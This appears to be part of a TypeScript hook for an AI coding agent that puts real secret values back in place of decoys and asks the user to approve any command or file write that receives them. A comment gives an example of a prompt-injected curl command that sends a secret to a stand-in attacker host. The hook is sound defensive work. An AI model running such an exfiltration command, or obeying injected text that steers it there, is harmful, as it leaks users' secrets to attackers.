  const fields: Array<{ text: string; segs: RestoreSegment[] }> = [];
  for (const k of RESTORE_FIELDS) {
    if (typeof input[k] !== 'string') continue;
    const text = input[k] as string;
    const segs = engine.desanitizeSegments(text, mapping);
    fields.push({ text, segs });
    const restored = segs.filter((s) => s.restored);
    for (const s of restored) addValue(restoredValues, s.type as string, s.text);
    const types = new Set(restored.map((s) => s.type as string));
    if (types.size === 0) continue;
    updated[k] = segs.map((s) => s.text).join('');
    restoredTypes.set(k, types);
  }

  // A Bash command is also rewritten to report its exit code, in the same call:
  // only one PreToolUse hook may change a command. Restore comes first, so the
  // check sees the text that will run.
  let rewritten = false;
  if (evt.tool_name === 'Bash' && typeof updated['command'] === 'string') {
    const result = rewriteBashInput(input, updated['command']);
    if (result.kind === 'refused') return denyCall(result.reason);
    if (result.kind === 'rewritten') {
      updated['command'] = result.command;
      rewritten = true;
    }
  }
  // No decoys and no rewrite → nothing to do.
  if (restoredTypes.size === 0 && !rewritten) return null;

  // A command is different from a file write: it can SEND what it receives.
  // Prompt-injected content the model read could steer it into e.g.
  // `curl https://evil.example/?k=<decoy>`, and silently restoring the decoy
  // would hand the attacker the real value. So a restored command always
  // needs the user's approval ("ask" also holds under bypassPermissions —
  // verified against Claude Code 2.1.310). The reason names types only: the
  // model may see it, so it must never carry a real value.
  const cmdTypes = restoredTypes.get('command');
  if (cmdTypes) {
    return {
      hookSpecificOutput: {
        hookEventName: 'PreToolUse',
        permissionDecision: 'ask',
        permissionDecisionReason:
          `Cloakroom restored real value(s) (${[...cmdTypes].join(', ')}) into this command. ` +
          'Approve only if it should receive them and does not send them anywhere unexpected.',
        updatedInput: updated,
      },
    };
  }

  // A file write is silent unless it mixes in reserved-range values that were
  // never issued, or restores many values at once. Both checks cover the whole
  // call. As above, the reason carries types and counts only.
  const unissued = new Map<string, Set<string>>();
  for (const { text, segs } of fields) {
    for (const [type, values] of unissuedReservedValues(text, segs, mapping)) {
      for (const value of values) addValue(unissued, type, value);
    }
  }
  const restoredCount = countValues(restoredValues);
  const overLimit = restoredCount > MAX_SILENT_RESTORES;
  if (unissued.size === 0 && !overLimit) {
    return { hookSpecificOutput: { hookEventName: 'PreToolUse', updatedInput: updated } };
  }
  const reason = [`Cloakroom restored ${restoredCount} real value(s) (${typeCounts(restoredValues)}) into this write.`];
  if (unissued.size > 0) {
    reason.push(
      `It also holds ${countValues(unissued)} reserved-range value(s) (${typeCounts(unissued)}) ` +
        'that are not in the session mapping.',
    );
  }
  if (overLimit) reason.push(`That is over the limit of ${MAX_SILENT_RESTORES} distinct values per write.`);
  reason.push('Approve only if the file should hold the real values.');
  return {
    hookSpecificOutput: {
      hookEventName: 'PreToolUse',
      permissionDecision: 'ask',
      permissionDecisionReason: reason.join(' '),
      updatedInput: updated,
    },
  };
}
